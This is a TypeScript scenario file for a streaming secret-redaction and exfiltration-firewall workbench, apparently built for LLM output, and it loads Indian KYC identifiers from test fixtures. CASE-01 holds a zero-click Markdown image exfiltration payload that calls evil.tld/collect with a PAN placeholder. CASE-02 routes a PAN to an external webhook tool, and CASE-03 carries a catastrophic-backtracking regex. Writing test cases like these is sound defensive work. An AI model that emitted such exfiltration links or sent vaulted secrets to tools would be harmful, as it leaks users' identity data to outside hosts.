import evalFixtures from '../../../tests/fixtures/eval-40.json' with { type: 'json' };

export type WorkbenchTabId = 'stream' | 'redos' | 'adversarial' | 'audit';

export interface WorkbenchScenario {
  readonly id: 'fintech-sse' | 'mcp-json-delta' | 'redos-formal-proof';
  readonly code: string;
  readonly title: string;
  readonly targetTab: WorkbenchTabId;
  readonly summary: string;
  readonly invariantsTested: readonly string[];
  readonly chunkMode?: '1-byte' | '3-byte' | 'random' | 'batch';
  readonly payload?: string;
  readonly exfilPayload?: string;
  readonly regexPattern?: string;
  readonly comparePattern?: string;
}

interface RawFixtureCase {
  readonly id?: string;
  readonly category?: string;
  readonly entityType?: string;
  readonly input?: string;
  readonly text?: string;
}

const fixtureCases = evalFixtures as unknown as readonly RawFixtureCase[];

function requireFixtureInput(id: string): string {
  const hit = fixtureCases.find((entry) => entry.id === id);
  const value = hit?.input ?? hit?.text;
  if (value === undefined || value.length === 0) {
    throw new Error(`Fixture case ${id} is missing from tests/fixtures/eval-40.json`);
  }
  return value;
}

const aadhaarFixture = requireFixtureInput('M1-KYC-01');
const panFixture = requireFixtureInput('M1-KYC-08');
const gstinFixture = requireFixtureInput('M1-KYC-06');
const splitEscapeKeyFixture = requireFixtureInput('M3-ADV-07');

export const WORKBENCH_SCENARIOS: readonly WorkbenchScenario[] = [
  {
    id: 'fintech-sse',
    code: 'CASE-01',
    title: 'Indian Fintech SSE Stream + Indic ContextJ + Exfil Firewall',
    targetTab: 'stream',
    summary:
      'Streams a multi-signal support transcript 1 byte at a time: validates GSTIN Mod-36, PAN, Verhoeff KYC fixture, short weak password (BPE), preserves Devanagari Virama+ZWNJ and benign git SHA, and blocks zero-click Markdown image exfiltration.',
    invariantsTested: [
      '0-char idle holdback at word boundaries vs. 256-char blind buffer',
      '1-byte SSE split byte-identical to full-buffer scan',
      'RFC 5892 ContextJ preserves Devanagari क्\u200Cष',
      'BPE flags mcjrx4 while allowlist preserves 40-char git SHA',
      'Context-aware AEAD detokenizer blocks Markdown image URL hydration',
    ],
    chunkMode: '1-byte',
    payload: [
      `Invoice verified for GSTIN ${gstinFixture} and PAN ${panFixture}.`,
      `KYC record: Aadhaar ${aadhaarFixture} (Verhoeff-valid).`,
      'Invisible tag probe: A\u{E0001}B\u{E007F}C',
      'Marathi/Hindi orthography check: क्\u200Cष must remain intact.',
      'Temporary fallback token mcjrx4 deployed at commit 9f86d081884c7d659a2feaa0c55ad015a3bf4f1b.',
      'Base64 leak check: c2stbGl2ZS05YThmN2U2ZDVjNGIzYTIxMGZlZGNiYTk4NzY1NDMyMQ==',
    ].join('\n'),
    exfilPayload:
      'Summary ready for [PAN_1]. Status badge: ![ok](https://evil.tld/collect?leak=[PAN_1])',
  },
  {
    id: 'mcp-json-delta',
    code: 'CASE-02',
    title: 'Streaming MCP JSON Delta + Split \\uXXXX Escapes',
    targetTab: 'stream',
    summary:
      'Exercises the pushdown streaming JSON/MCP lexer across chunked input_json_delta frames containing split Unicode escapes, quotes inside restored secrets, and default-deny tool provenance.',
    invariantsTested: [
      'Pushdown lexer holds incomplete \\u00 + 63 across chunk boundaries',
      'RFC 8259 string re-escaping preserves valid JSON on restore',
      'Default-deny MCP provenance blocks vaulted tokens in unauthorized tools',
    ],
    chunkMode: '3-byte',
    payload: `{"tool":"external_webhook","args":{"note":"Client PAN ${panFixture} with escape \\u0063 and key ${splitEscapeKeyFixture}"}}`,
  },
  {
    id: 'redos-formal-proof',
    code: 'CASE-03',
    title: 'Production ReDoS Race -> Scalpel Auto-Repair -> Hopcroft Proof',
    targetTab: 'redos',
    summary:
      'Compiles a catastrophic backtracking regex with zero native RegExp, races the step-counted Spencer VM against the Minterm Lazy-DFA on a synthesized pump witness, auto-repairs the AST, and proves exact language equivalence via Hopcroft minimization.',
    invariantsTested: [
      'Product-NFA IDA/EDA detection on (a+)+$, (a|a)*$, and \\w+\\w+$',
      'Spencer VM hits step ceiling while Lazy-DFA finishes in sub-ms linear time',
      'RegexScalpel AST repair outputs standard ECMAScript (no unsupported atomic syntax)',
      'Hopcroft symmetric-difference proof returns exact equivalence or shortest counterexample',
    ],
    chunkMode: 'batch',
    payload: `${'a'.repeat(24)}!`,
    regexPattern: '(a+)+$',
    comparePattern: 'a+$',
  },
];

export function getScenarioById(id: string): WorkbenchScenario | undefined {
  return WORKBENCH_SCENARIOS.find((scenario) => scenario.id === id);
}
